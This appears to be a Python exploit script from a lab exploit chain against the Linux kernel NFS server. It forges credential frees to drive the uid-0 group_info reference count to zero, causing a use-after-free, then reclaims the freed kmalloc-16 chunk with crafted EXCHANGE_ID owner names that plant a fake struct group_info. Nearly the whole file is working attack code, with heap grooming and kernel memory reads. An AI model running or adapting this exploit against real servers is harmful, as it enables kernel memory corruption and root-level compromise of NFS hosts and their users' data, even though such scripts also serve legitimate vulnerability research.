#!/usr/bin/env python3
"""uid0_reclaim.py -- prove that (a) the uid-0 auth.unix.gid group_info can be
over-released to zero and kfree()d with two forged free_svc_cred() calls and
(b) the freed kmalloc-16 chunk is reclaimed by a 16-byte EXCHANGE_ID owner
name carrying our bytes (a fake struct group_info).

LAB ONLY.  Leaves the uid-0 cache entry dangling; the instance must be reset.

  sudo -n env TF_KC=1 BOOT_ID=... TF_LIVE_JSONL=/tmp/x.jsonl \
       python3 uid0_reclaim.py 10.0.3.50 2049
"""
import json
import os
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("TF_HOST", "10.0.3.50")
PORT = int(sys.argv[2] if len(sys.argv) > 2 else os.environ.get("TF_PORT", "2049"))
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
os.environ.setdefault("TF_PREFLIGHT", "0")
os.environ.setdefault("BOOT_ID", "rc%d" % int(time.time()))
os.environ.setdefault("TF_LIVE_JSONL", "/tmp/tf_uid0_reclaim_%s.jsonl" % os.environ["BOOT_ID"])
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]

HERE = os.path.dirname(os.path.abspath(__file__))
EXP = os.environ.get("EXP_DIR", "/home/lab/nfs2root/experiments")
for p in (EXP, HERE):
    if p not in sys.path:
        sys.path.insert(0, p)

import tf2_endgame2 as T                                      # noqa: E402
import zf_exploit3 as Z                                       # noqa: E402
import cl_util as U                                           # noqa: E402

NATT = int(os.environ.get("RC_ATTEMPTS", "64"))
GID0 = int(os.environ.get("RC_GID", "424242"))


def usage(addr):
    try:
        return struct.unpack("<iI", T.KCX.read(addr, 8))
    except Exception:                                          # noqa: BLE001
        return None


def read16(addr):
    try:
        return T.KCX.read(addr, 16)
    except Exception:                                          # noqa: BLE001
        return None


def exch_name(name):
    """One EXCHANGE_ID on a fresh AUTH_NULL transport with `name` as owner."""
    c = Z.Transport(HOST, PORT, {}, "rcclaim")
    try:
        body = (Z.p32(Z.OP_EXCHANGE_ID)
                + Z.p64(int.from_bytes(os.urandom(8), "big"))
                + Z.opaque(name) + Z.p32(0) + Z.p32(0) + Z.p32(0))
        st, rb, _f = c.call(Z.compound(b"", [body]), label="rc_xid")
        st2, ops = Z.walk(rb)
        return st2, (ops[0][1] if ops else None)
    finally:
        try:
            c.close()
        except Exception:                                      # noqa: BLE001
            pass


def main():
    if not T.KCX.on:
        print("[!] need TF_KC=1 and root", flush=True)
        return 3
    print("[*] uid0 reclaim probe  boot=%s" % os.environ["BOOT_ID"],
          flush=True)
    ch = T._new_chain()
    sid = T.build_victim(ch, None, index=0)
    offmap, blob, info = T.wire_map(ch, sid)
    if offmap is None:
        print("[!] no wire map: %s" % (info,), flush=True)
        return 3
    ch.map_offsets(sid, offmap)
    sl = None
    for _ in range(4):
        sl = T.KCX.sess(sid)
        if sl:
            break
        time.sleep(2)
    if not sl:
        print("[!] session not found in kcore", flush=True)
        return 3
    # put uid 0 into a visible victim slot (the victim's own uids are 4242+i)
    held = sorted(i for i in offmap if i != info.get("anchor"))[3]
    st = U.hold_uid(ch, T, Z, sid, held, 0)
    if st != Z.E_OK:
        print("[!] uid-0 store on slot %d -> %s" % (held, Z.status_name(st)),
              flush=True)
        return 3
    recs = {}
    for idx in sorted(offmap):
        r = U.read_slot(T, Z, sl, idx)
        if r and r["gi"] and r["flavor"] == 1:
            recs[idx] = dict(off=offmap[idx], gi=r["gi"], uid=r["uid"],
                             gid=r["gid"])
    tgt = (held, recs[held]) if held in recs and recs[held]["uid"] == 0 else None
    if tgt is None:
        print("[!] no visible slot with uid 0 (visible=%d)" % len(recs),
              flush=True)
        return 3
    tidx, tr = tgt
    A = tr["gi"]
    u0 = usage(A)
    print("[*] target slot %d uid=0 A=%#x usage/ngroups=%s align16=%d "
          "align64=%d" % (tidx, A, u0, A & 0xF, A & 0x3F), flush=True)
    if u0 is None:
        return 3
    time.sleep(1.0)
    u0b = usage(A)
    if u0b is not None and u0b[0] < u0[0]:
        u0 = u0b
    print("[*] steady usage/ngroups=%s" % (u0,), flush=True)
    pairs = [(w, t) for (w, t) in ch.pairs.get(sid, [])
             if t != tidx and w != tidx and t in recs
             and recs[t]["gi"] != A]
    nrel = int(os.environ.get("RC_RELEASES", str(max(2, u0[0]))))
    print("[*] will forge %d release(s) to drive usage %d -> 0"
          % (nrel, u0[0]), flush=True)
    if len(pairs) < nrel:
        print("[!] need %d pairs, have %d" % (nrel, len(pairs)), flush=True)
        return 3
    print("[*] forging A into successors %s then free_svc_cred -> put(A)"
          % [t for _w, t in pairs[:nrel]], flush=True)
    hist = [u0[0]]
    done = 0
    for w, t in pairs:
        if done >= nrel:
            break
        # arm by two stores with a seqid sweep (robust after any extra store)
        st1, _q1, _t1 = T.store_sweep(ch, sid, w,
                                      T.C2.build_arm(T.ARM_DATALEN),
                                      "rc_arm1_%d" % done, 1)
        if st1 not in Z.STORE_OK:
            print("[.] pair %d->%d: arm1 %s, next pair"
                  % (w, t, Z.status_name(st1)), flush=True)
            continue
        v = Z.seqid_after_store(64)
        if v is not None:
            ch.seqid[(sid, t)] = v          # CORRECTION 2 (ch.store resync)
        st2, _q2, _t2 = T.store_sweep(
            ch, sid, w, T.tag_short_gi(A, recs[t]["uid"], recs[t]["gid"]),
            "rc_arm2_%d" % done, 1)
        v = Z.seqid_after_store(42)
        if v is not None:
            ch.seqid[(sid, t)] = v
        if st2 not in Z.STORE_OK:
            print("[.] pair %d->%d: arm2 %s, next pair"
                  % (w, t, Z.status_name(st2)), flush=True)
            continue
        # SAFETY GATE (the measured nfsd4_sequence_done -> kfree hazard):
        # free_svc_cred() kfree()s cr_principal and put()s cr_group_info of
        # the forged cred, so never free it unless both are clean.
        chk = U.read_slot(T, Z, sl, t)
        if not chk or chk["gi"] != A or chk["principal"] != 0 or chk["raw"] != 0:
            print("[.] pair %d->%d: forged cred not clean (gi=%#x pri=%#x "
                  "raw=%#x): skip, no free"
                  % (w, t, chk["gi"] if chk else 0,
                     chk["principal"] if chk else 0,
                     chk["raw"] if chk else 0), flush=True)
            continue
        T.free_slot(ch, sid, t, label="rcfree%d" % done)
        done += 1
        raw = read16(A)
        u = usage(A)
        hist.append(None if u is None else u[0])
        print("[*] after forged free %d (pair %d->%d): raw=%s usage=%s"
              % (done, w, t, raw.hex() if raw else None, hist[-1]), flush=True)
    freed = hist[-1] is None or hist[-1] == 0 or (u0[0] - hist[-1] >= nrel)
    print("[%s] usage history %s (start %d)"
          % ("FREED" if freed else "not freed", hist, u0[0]), flush=True)

    # Reclaim: payload is a valid 1-group group_info:
    #   usage=1, ngroups=1, gid[0]=G, 4 bytes pad -> 16 B -> kmalloc-16.
    payload = struct.pack("<iII", 1, 1, GID0) + b"\x00" * 4
    print("[*] reclaim: %d EXCHANGE_ID owner name(s) of %d bytes, payload=%s"
          % (NATT, len(payload), payload.hex()), flush=True)
    hit = None
    for k in range(NATT):
        # keep the first 8 bytes (fake usage/ngroups/gid) fixed, make later
        # bytes carry the attempt index only if GID is not the marker
        name = payload if k == 0 else (struct.pack("<iII", 1, 1, GID0 + k)
                                        + b"\x00" * 4)
        try:
            st, _x = exch_name(name)
        except Exception as exc:                               # noqa: BLE001
            print("[!] attempt %d: %r" % (k, exc), flush=True)
            continue
        raw = read16(A)
        if raw is not None and raw == name:
            hit = (k, raw)
            break
        if k < 3 or k % 8 == 0:
            print("[.] attempt %d st=%s A=%s" % (k, st,
                                                 raw.hex() if raw else None),
                  flush=True)
    if hit:
        k, raw = hit
        print("[RECLAIMED] attempt %d: A now holds %s" % (k, raw.hex()),
              flush=True)
        print("[*] fake group_info at A: usage=%d ngroups=%d gid0=%d (pad=%s)"
              % (struct.unpack_from("<iI", raw, 0)
                 + (struct.unpack_from("<I", raw, 8)[0], raw[12:].hex())),
              flush=True)
        print("[*] cache(0).gi == A, so a uid-0 AUTH_UNIX request would now "
              "use these attacker bytes (not sent: would oops on reset)",
              flush=True)
    else:
        print("[!] no EXCHANGE_ID owner name landed at A in %d attempts"
              % NATT, flush=True)
        # ASCII control to prove the class even if NUL-bearing names are
        # rejected/allocated elsewhere.
        asc = (b"RC" + struct.pack("<I", GID0 & 0xFFFFFFFF).hex().encode()
               + b"ABCDEFGHIJ")[:16]
        for k in range(16):
            nm = (asc[:12] + struct.pack("<I", k))
            st, _x = exch_name(nm)
            raw = read16(A)
            if raw is not None and raw == nm:
                print("[RECLAIMED-ASCII] attempt %d: A=%s" % (k, raw.hex()),
                      flush=True)
                break
        else:
            print("[!] ASCII control also missed A", flush=True)
    out = os.environ.get("RC_OUT", "/tmp/uid0_reclaim_%s.json"
                         % os.environ["BOOT_ID"])
    with open(out, "w") as fh:
        json.dump(dict(A="%#x" % A, slot=tidx, usage=hist,
                       payload=payload.hex(), hit=bool(hit),
                       hit_raw=hit[1].hex() if hit else None), fh)
    print("[*] wrote %s" % out, flush=True)
    return 0 if hit else 2


if __name__ == "__main__":
    sys.exit(main())
